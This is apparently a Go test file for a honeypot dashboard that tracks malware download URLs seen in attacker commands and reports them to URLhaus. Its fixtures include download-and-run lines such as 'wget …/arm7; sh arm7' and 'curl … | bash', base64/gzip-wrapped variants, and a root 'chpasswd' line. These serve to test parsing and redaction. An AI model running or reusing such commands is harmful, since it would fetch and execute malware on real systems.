package main

import (
	"context"
	"encoding/json"
	"errors"
	"io"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"strings"
	"testing"
	"time"
)

// listURLhaus is a fake URLhaus whose answers can change: url -> its JSON. An
// answer of "down" is a failure, nothing means not listed.
func listURLhaus(t *testing.T) (list map[string]string, sent, looked *[]string) {
	list, sent, looked = map[string]string{}, &[]string{}, &[]string{}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path != "/v1/url/" {
			b, _ := io.ReadAll(r.Body)
			*sent = append(*sent, string(b))
			io.WriteString(w, "ok")
			return
		}
		u := r.PostFormValue("url")
		*looked = append(*looked, u)
		switch a := list[u]; a {
		case "":
			io.WriteString(w, `{"query_status":"no_results"}`)
		case "down":
			w.WriteHeader(502)
		default:
			io.WriteString(w, a)
		}
	}))
	t.Cleanup(srv.Close)
	t.Setenv("URLHAUS_URL", srv.URL+"/api/")
	t.Setenv("URLHAUS_API", srv.URL+"/v1/")
	return
}

func haus(status, larted, lastOnline string) string {
	return `{"query_status":"ok","url_status":"` + status + `","date_added":"2026-12-20 08:00:00 UTC","larted":"` + larted + `","last_online":` + lastOnline + `,"takedown_time_seconds":null,"payloads":[{"signature":"Mirai"}]}`
}

func downRow(t *testing.T, b *brain, u string) downView {
	t.Helper()
	b.mu.Lock()
	defer b.mu.Unlock()
	list, _ := b.downViews(time.Now())
	for _, v := range list {
		if v.URL == u {
			return v
		}
	}
	t.Fatalf("%s is not in the lab", u)
	return downView{}
}

const downURL = "http://94.102.61.22/b/arm7"

func TestLookupReadsWhatURLhausKnows(t *testing.T) {
	list, _, _ := listURLhaus(t)
	list[downURL] = `{"query_status":"ok","url_status":"offline","date_added":"2026-12-20 08:00:00 UTC","larted":"true","last_online":"2026-12-22 09:30:00 UTC","takedown_time_seconds":178200,"payloads":[]}`
	a, err := lookURLhaus(context.Background(), downURL, "k3y")
	if err != nil || a.Listed != "offline" || !a.Larted || a.LastOn != "2026-12-22T09:30:00Z" || a.Added != "2026-12-20T08:00:00Z" || a.Took != 178200 {
		t.Fatalf("%v %+v", err, a)
	}
	list[downURL] = haus("online", "false", "null")
	if a, _ = lookURLhaus(context.Background(), downURL, "k3y"); a.Larted || a.LastOn != "" || a.Took != 0 || a.Malware != "Mirai" {
		t.Fatalf("%+v", a)
	}
}

func TestDownStates(t *testing.T) {
	now := time.Date(2026, 12, 24, 12, 0, 0, 0, time.UTC)
	at := func(h int) string { return now.Add(time.Duration(h) * time.Hour).Format(time.RFC3339) }
	for want, n := range map[string]urlNote{
		"wait":    {Used: at(-1)},
		"new":     {Used: at(-1), Checked: at(-1)},
		"old":     {Used: at(-49), Checked: at(-1)},
		"known":   {Used: at(-90), Checked: at(-1), Listed: "online"},
		"covered": {Used: at(-1), Checked: at(-1), Listed: "online", Larted: true},
		"unsure":  {Used: at(-1), Checked: at(-1), Listed: "unknown"},
		"gone":    {Used: at(-2), Checked: at(-1), Listed: "offline"},
		"skip":    {Used: at(-1), Skip: at(-1), Listed: "online"},
		"sent":    {Used: at(-90), Sent: at(-1)},
		"up":      {Sent: at(-1), Listed: "online", Larted: true},
		"down":    {Told: map[string]string{"host": at(-1)}, Listed: "offline"},
		"unknown": {Sent: at(-1), Listed: "unknown"},
	} {
		if got := n.state(now); got != want {
			t.Errorf("%+v: %s, want %s", n, got, want)
		}
	}
	// used again after URLhaus saw it offline: worth another question
	if got := (&urlNote{Used: at(-1), Checked: at(-2), Listed: "offline"}).state(now); got != "wait" {
		t.Error(got)
	}
	// nobody knows when it was used: not fresh
	if got := (&urlNote{Seen: at(-1)}).state(now); got != "old" {
		t.Error(got)
	}
}

// Whatever the page showed, URLhaus is asked again right before a send.
func TestSendAsksFirst(t *testing.T) {
	list, sent, looked := listURLhaus(t)
	b := urlBrain(t, "9.9.9.9", "wget "+downURL+"; sh arm7")
	ctx := context.Background()

	list[downURL] = "down"
	if err := b.downSend(ctx, downURL); err == nil || len(*sent) != 0 {
		t.Fatal("sent without an answer", err, *sent)
	}
	if v := downRow(t, b, downURL); v.State != "wait" || v.Tried == "" {
		t.Errorf("%+v", v)
	}
	list[downURL] = haus("online", "false", "null")
	if err := b.downSend(ctx, downURL); err != nil || len(*sent) != 0 {
		t.Fatal("a duplicate went out", err, *sent)
	}
	if v := downRow(t, b, downURL); v.State != "known" || v.Sent != "" {
		t.Errorf("%+v", v)
	}
	delete(list, downURL)
	b.downAsk(ctx, downURL) // gone from the list
	if err := b.downSend(ctx, downURL); err != nil || len(*sent) != 1 || len(*looked) != 4 {
		t.Fatal(err, *sent, *looked)
	}
	if v := downRow(t, b, downURL); v.State != "sent" || v.Sent == "" {
		t.Errorf("%+v", v)
	}
	if err := b.downSend(ctx, downURL); err == nil || len(*sent) != 1 {
		t.Error("sent twice")
	}
	if err := b.downSend(ctx, "http://94.102.61.22/never"); !errors.Is(err, errLabGone) {
		t.Error("an address nobody used", err)
	}
}

func TestDossierSendAsksFirst(t *testing.T) {
	list, sent, _ := listURLhaus(t)
	other := "http://94.102.61.22/b/mips"
	b := urlBrain(t, "9.9.9.9", "wget "+downURL+"; wget "+other)
	list[downURL] = haus("online", "false", "null")
	done, _, err := b.reportURLhaus("9.9.9.9", []string{downURL, other})
	if err != nil || len(done) != 1 || done[0] != other || len(*sent) != 1 || strings.Contains((*sent)[0], downURL) {
		t.Fatal(done, err, *sent)
	}
	if v := urlRow(t, b, "9.9.9.9", downURL); v.Label != "malware" || v.CanSend {
		t.Errorf("%+v", v)
	}
}

// URLhaus takes only what still works: two days without a sign of life are too many.
func TestOldAddressesAreNotSent(t *testing.T) {
	_, sent, _ := listURLhaus(t)
	b := urlBrain(t, "9.9.9.9", "wget "+downURL)
	b.mu.Lock()
	b.S.URLInfo[downURL].Used = time.Now().Add(-49 * time.Hour).UTC().Format(time.RFC3339)
	b.mu.Unlock()
	if err := b.downSend(context.Background(), downURL); err == nil {
		t.Error("sent an old one from the lab")
	}
	if _, _, err := b.reportURLhaus("9.9.9.9", []string{downURL}); err == nil {
		t.Error("sent an old one from the dossier")
	}
	if len(*sent) != 0 || urlRow(t, b, "9.9.9.9", downURL).CanSend || downRow(t, b, downURL).State != "old" {
		t.Error(*sent)
	}
}

// A restart reads the old logs again: that is not an attacker using the address.
func TestOldLogsKeepTheirDate(t *testing.T) {
	b := urlBrain(t, "9.9.9.9", "ls")
	old := time.Now().Add(-72 * time.Hour)
	b.mu.Lock()
	b.profile("9.9.9.9")
	b.keepURLs(old, "ssh", "9.9.9.9", "wget "+downURL, urlsUnder("wget "+downURL))
	b.mu.Unlock()
	if v := downRow(t, b, downURL); v.State != "old" || v.Used != old.UTC().Format(time.RFC3339) || v.First != v.Used {
		t.Errorf("%+v", v)
	}
	b.mu.Lock()
	b.seeURLs("adb", "9.9.9.8", "wget "+downURL)
	b.keepURLs(old, "ssh", "9.9.9.9", "wget "+downURL, urlsUnder("wget "+downURL))
	b.mu.Unlock()
	if v := downRow(t, b, downURL); v.State != "wait" || v.Attackers != 2 || len(v.Traps) != 2 || v.First != old.UTC().Format(time.RFC3339) {
		t.Errorf("%+v", v)
	}
}

// Profiles are forgotten, a few hundred at a time: what their addresses did is not.
func TestAddressesOutliveTheirAttackers(t *testing.T) {
	b := urlBrain(t, "9.9.9.9", "wget "+downURL)
	now := time.Now().UTC().Format(time.RFC3339)
	b.mu.Lock()
	b.seeURLs("adb", "9.9.9.8", "wget "+downURL)
	b.S.URLInfo[downURL] = &urlNote{Seen: now, IPs: b.S.URLInfo[downURL].IPs} // as an older version left it
	delete(b.S.Profiles, "9.9.9.9")
	delete(b.S.Profiles, "9.9.9.8")
	for _, ip := range []string{"9.9.9.9", "9.9.9.7"} {
		b.keepURLs(time.Now(), "ssh", ip, "wget "+downURL+"; sh arm7", urlsUnder("wget "+downURL+"; sh arm7"))
	}
	b.keepURLs(time.Now(), "ssh", "9.9.9.9", "wget http://94.102.61.22/new", urlsUnder("wget http://94.102.61.22/new"))
	left := len(b.S.Profiles)
	b.mu.Unlock()
	if v := downRow(t, b, downURL); v.State != "wait" || v.Attackers != 3 || v.Cmd == "" || !v.Run || left != 0 || len(b.S.URLInfo) != 1 {
		t.Errorf("%+v, %d profiles, %d addresses", v, left, len(b.S.URLInfo))
	}
}

func TestOfflineAfterTheReport(t *testing.T) {
	list, _, _ := listURLhaus(t)
	b := urlBrain(t, "9.9.9.9", "wget "+downURL)
	ctx := context.Background()
	if err := b.downSend(ctx, downURL); err != nil {
		t.Fatal(err)
	}
	stats := func() downStats {
		b.mu.Lock()
		defer b.mu.Unlock()
		_, s := b.downViews(time.Now())
		return s
	}
	// never seen working since the report: offline, but not after it
	list[downURL] = haus("offline", "false", `"2026-01-01 00:00:00 UTC"`)
	b.downAsk(ctx, downURL)
	if v, s := downRow(t, b, downURL), stats(); v.State != "down" || v.After || s.Down != 0 || s.Reported != 1 {
		t.Errorf("%+v %+v", v, s)
	}
	list[downURL] = haus("online", "false", "null")
	b.downAsk(ctx, downURL)
	if v, s := downRow(t, b, downURL), stats(); v.State != "up" || s.Up != 1 {
		t.Errorf("%+v %+v", v, s)
	}
	list[downURL] = haus("offline", "true", "null")
	b.downAsk(ctx, downURL)
	if v, s := downRow(t, b, downURL), stats(); v.State != "down" || !v.After || v.Off == "" || s.Down != 1 || s.Up != 0 {
		t.Errorf("%+v %+v", v, s)
	}
	b.mu.Lock()
	defer b.mu.Unlock()
	if g := b.game(); g.Unlocked["down_first"] == "" || g.Unlocked["down_dark"] == "" {
		t.Error("achievements", g.Unlocked)
	}
}

// An address found online by an older version, which did not keep the date.
func TestOfflineAfterAnOlderVersion(t *testing.T) {
	list, _, _ := listURLhaus(t)
	b := urlBrain(t, "9.9.9.9", "wget "+downURL)
	b.mu.Lock()
	n := b.S.URLInfo[downURL]
	n.Sent, n.Checked, n.Listed = "2026-12-20T10:00:00Z", "2026-12-22T10:00:00Z", "online"
	b.mu.Unlock()
	list[downURL] = haus("offline", "false", "null")
	b.downAsk(context.Background(), downURL)
	if v := downRow(t, b, downURL); !v.After || v.Off != "2026-12-22T10:00:00Z" {
		t.Errorf("%+v", v)
	}
}

func TestDownMarks(t *testing.T) {
	listURLhaus(t)
	b := urlBrain(t, "9.9.9.9", "wget "+downURL)
	b.mu.Lock()
	if b.downMark(downURL, "nobody", true) == nil || b.downMark("http://x.example/y", "skip", true) != errLabGone {
		t.Error("anything goes")
	}
	b.downMark(downURL, "skip", true)
	b.mu.Unlock()
	if v := downRow(t, b, downURL); v.State != "skip" {
		t.Errorf("%+v", v)
	}
	b.mu.Lock()
	b.downMark(downURL, "skip", false)
	b.downMark(downURL, "host", true)
	b.mu.Unlock()
	if v := downRow(t, b, downURL); v.State != "sent" || v.Told["host"] == "" || v.Reported == "" {
		t.Errorf("%+v", v)
	}
	b.mu.Lock()
	b.downMark(downURL, "host", false)
	b.mu.Unlock()
	if v := downRow(t, b, downURL); v.State != "wait" {
		t.Errorf("%+v", v)
	}
}

func TestDownLayers(t *testing.T) {
	u := "http://94.102.61.22/k7/x.sh"
	in := "curl -s " + u + " | bash"
	twice := "echo " + b64("echo "+b64(in)+" | base64 -d | bash") + " | base64 -d | bash"
	b := urlBrain(t, "9.9.9.9", twice)
	v := downRow(t, b, u)
	if v.Cmd != twice || len(v.Layers) != 2 || v.Layers[0].How != "base64" || v.Layers[1].Text != in || !v.Locked {
		t.Fatalf("%+v", v)
	}
	b.mu.Lock()
	b.downMark(u, "open", true)
	b.mu.Unlock()
	if v = downRow(t, b, u); v.Locked {
		t.Error("still locked")
	}
	z := "http://94.102.61.22/z.sh"
	b = urlBrain(t, "9.9.9.9", "echo "+b64(gz("wget -q "+z+" -O- | sh"))+" | base64 -d | gunzip | sh")
	if v = downRow(t, b, z); len(v.Layers) != 1 || v.Layers[0].How != "base64 + gzip" {
		t.Errorf("%+v", v.Layers)
	}
	b = urlBrain(t, "9.9.9.9", "wget "+z)
	if v = downRow(t, b, z); v.Locked || len(v.Layers) != 0 || v.Cmd != "wget "+z {
		t.Errorf("%+v", v)
	}
}

func TestDownCommandHidesPasswords(t *testing.T) {
	b := urlBrain(t, "9.9.9.9", "echo 'root:hunter2secret' | chpasswd; wget "+downURL)
	raw, _ := json.Marshal(downRow(t, b, downURL))
	state, _ := json.Marshal(b.S.URLInfo)
	if strings.Contains(string(raw)+string(state), "hunter2secret") {
		t.Errorf("%s", raw)
	}
	hid := "http://94.102.61.22/h.sh"
	b = urlBrain(t, "9.9.9.9", "echo "+b64("echo 'root:hunter2secret' | chpasswd; wget "+hid)+" | base64 -d | sh")
	if v := downRow(t, b, hid); len(v.Layers) != 1 || strings.Contains(v.Layers[0].Text, "hunter2secret") {
		t.Errorf("%+v", v)
	}
}

func TestDownKind(t *testing.T) {
	for u, want := range map[string]string{
		downURL: "box",
		"https://bakery.example.org/wp-content/uploads/x.sh": "site",
		"https://school.example.com/images/k":                "site",
		"http://cdn.example.net/p/64":                        "odd",
		"https://raw.githubusercontent.com/a/b/i.sh":         "shared",
	} {
		if got := downKind(u); got != want {
			t.Errorf("%s: %s, want %s", u, got, want)
		}
	}
}

// The name of an attacker's host is looked up on a click and at no other time.
func TestDownHostOnlyOnAClick(t *testing.T) {
	list, _, _ := listURLhaus(t)
	asked := 0
	old, oldAbusix := downResolve, abusixLookup
	defer func() { downResolve, abusixLookup = old, oldAbusix }()
	downResolve = func(_ context.Context, host string) ([]netip.Addr, error) {
		asked++
		return []netip.Addr{netip.MustParseAddr("10.0.0.1"), netip.MustParseAddr("185.220.101.7")}, nil
	}
	abusixLookup = func(string) string { return "" }
	rdap := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		io.WriteString(w, `{"startAddress":"185.220.100.0","endAddress":"185.220.103.255","name":"EXAMPLE-NET","entities":[{"roles":["abuse"],"vcardArray":["vcard",[["email",{},"text","abuse@example.com"]]]}]}`)
	}))
	defer rdap.Close()
	t.Setenv("ATLAS_RDAP_URL", rdap.URL+"/")
	u := "http://cdn.example.net/p/64"
	b := urlBrain(t, "9.9.9.9", "wget "+u)
	ctx := context.Background()
	b.downAuto(true)
	b.downTick(ctx, time.Now())
	b.downSend(ctx, u)
	downRow(t, b, u)
	if asked != 0 {
		t.Fatal("looked up by itself")
	}
	_ = list
	if err := b.downHost(ctx, u); err != nil || asked != 1 {
		t.Fatal(err, asked)
	}
	if h := downRow(t, b, u).Host; h == nil || h.Abuse != "abuse@example.com" || h.IP != "185.220.101.7" {
		t.Errorf("%+v", h)
	}
}

func TestAutomaticCheck(t *testing.T) {
	list, sent, looked := listURLhaus(t)
	b := urlBrain(t, "9.9.9.9", "wget "+downURL)
	ctx, now := context.Background(), time.Now()
	b.downTick(ctx, now)
	if len(*looked) != 0 {
		t.Fatal("it starts off")
	}
	b.downAuto(true)
	b.downTick(ctx, now)
	b.downTick(ctx, now)
	if len(*looked) != 1 || len(*sent) != 0 {
		t.Fatalf("one question for each address, and never a report: %v %v", *looked, *sent)
	}
	// a report is followed once a day, until the address is offline
	b.downSend(ctx, downURL)
	list[downURL] = haus("online", "false", "null")
	b.downTick(ctx, now)
	if len(*looked) != 2 {
		t.Fatal("asked again too soon", *looked)
	}
	b.downTick(ctx, now.Add(25*time.Hour))
	if len(*looked) != 3 || downRow(t, b, downURL).State != "up" {
		t.Fatal(*looked)
	}
	list[downURL] = haus("offline", "false", "null")
	b.downTick(ctx, now.Add(50*time.Hour))
	b.downTick(ctx, now.Add(99*time.Hour))
	if len(*looked) != 4 || downRow(t, b, downURL).State != "down" {
		t.Fatal(*looked)
	}
	b.save()
	if again := newBrain(b.cfg); !again.S.URLAuto.On {
		t.Error("forgotten at a restart")
	}
}

func TestAutomaticCheckHasALimit(t *testing.T) {
	list, _, looked := listURLhaus(t)
	b := urlBrain(t, "9.9.9.9")
	b.mu.Lock()
	for i := range 40 {
		u := downURL + strings.Repeat("x", i+1)
		list[u] = "down"
		b.seeURLs("ssh", "9.9.9."+string(rune('1'+i%9)), "wget "+u)
	}
	b.mu.Unlock()
	b.downAuto(true)
	now := time.Date(2030, 1, 1, 1, 0, 0, 0, time.UTC)
	b.mu.Lock()
	for _, n := range b.S.URLInfo {
		n.Used = now.Format(time.RFC3339)
	}
	b.mu.Unlock()
	for i := range 90 {
		b.downTick(context.Background(), now.Add(time.Duration(i)*time.Minute))
	}
	if len(*looked) != downPerDay {
		t.Errorf("%d questions in a day", len(*looked))
	}
}

func TestReportedAddressesAreNotForgotten(t *testing.T) {
	b := urlBrain(t, "9.9.9.9", "wget "+downURL)
	b.mu.Lock()
	defer b.mu.Unlock()
	b.S.URLInfo[downURL].Sent, b.S.URLInfo[downURL].Seen = "2020-01-01T00:00:00Z", "2020-01-01T00:00:00Z"
	for i := range urlInfoMax + 5 {
		b.S.URLInfo[strings.Repeat("a", 5)+string(rune(i+1000))] = &urlNote{Seen: "2026-01-01T00:00:00Z"}
	}
	b.seeURLs("ssh", "9.9.9.8", "wget http://94.102.61.22/other")
	if b.S.URLInfo[downURL] == nil || len(b.S.URLInfo) > urlInfoMax {
		t.Error(len(b.S.URLInfo))
	}
}

func TestDownAPI(t *testing.T) {
	_, sent, _ := listURLhaus(t)
	b := newBrain(config{DataDir: t.TempDir(), DashUser: "admin", DashPass: "pw", Public: true, URLhausKey: "k3y"})
	b.mu.Lock()
	b.seeURLs("ssh", "9.9.9.9", "wget "+downURL)
	b.mu.Unlock()
	h := b.routes()
	for _, p := range []string{"check", "send", "mark", "host", "auto"} {
		if w := do(h, "GET", "/api/lab/"+p, ""); w.Code != 401 {
			t.Errorf("%s without a password: %d", p, w.Code)
		}
		if w := labPost(h, "/api/lab/"+p, `{"url":"`+downURL+`"}`, false); w.Code != 405 {
			t.Errorf("%s without X-Atlas: %d", p, w.Code)
		}
		if w := do(h, "GET", "/public/api/lab/"+p, ""); w.Code != 404 {
			t.Errorf("%s in public: %d", p, w.Code)
		}
	}
	if len(*sent) != 0 {
		t.Fatal(*sent)
	}
	w := labPost(h, "/api/lab/send", `{"url":"`+downURL+`"}`, true)
	var got struct{ URL downView }
	if json.Unmarshal(w.Body.Bytes(), &got); w.Code != 200 || got.URL.State != "sent" || len(*sent) != 1 {
		t.Fatal(w.Code, w.Body.String())
	}
	if w = labPost(h, "/api/lab/auto", `{"on":true}`, true); w.Code != 200 || !b.S.URLAuto.On {
		t.Error(w.Code, w.Body.String())
	}
	if s := do(h, "GET", "/api/lab", basicPW).Body.String(); !strings.Contains(s, `"urls":[{`) || !strings.Contains(s, `"auto":{"key":true,"max":30,"on":true,"used":0}`) {
		t.Error(s)
	}
}
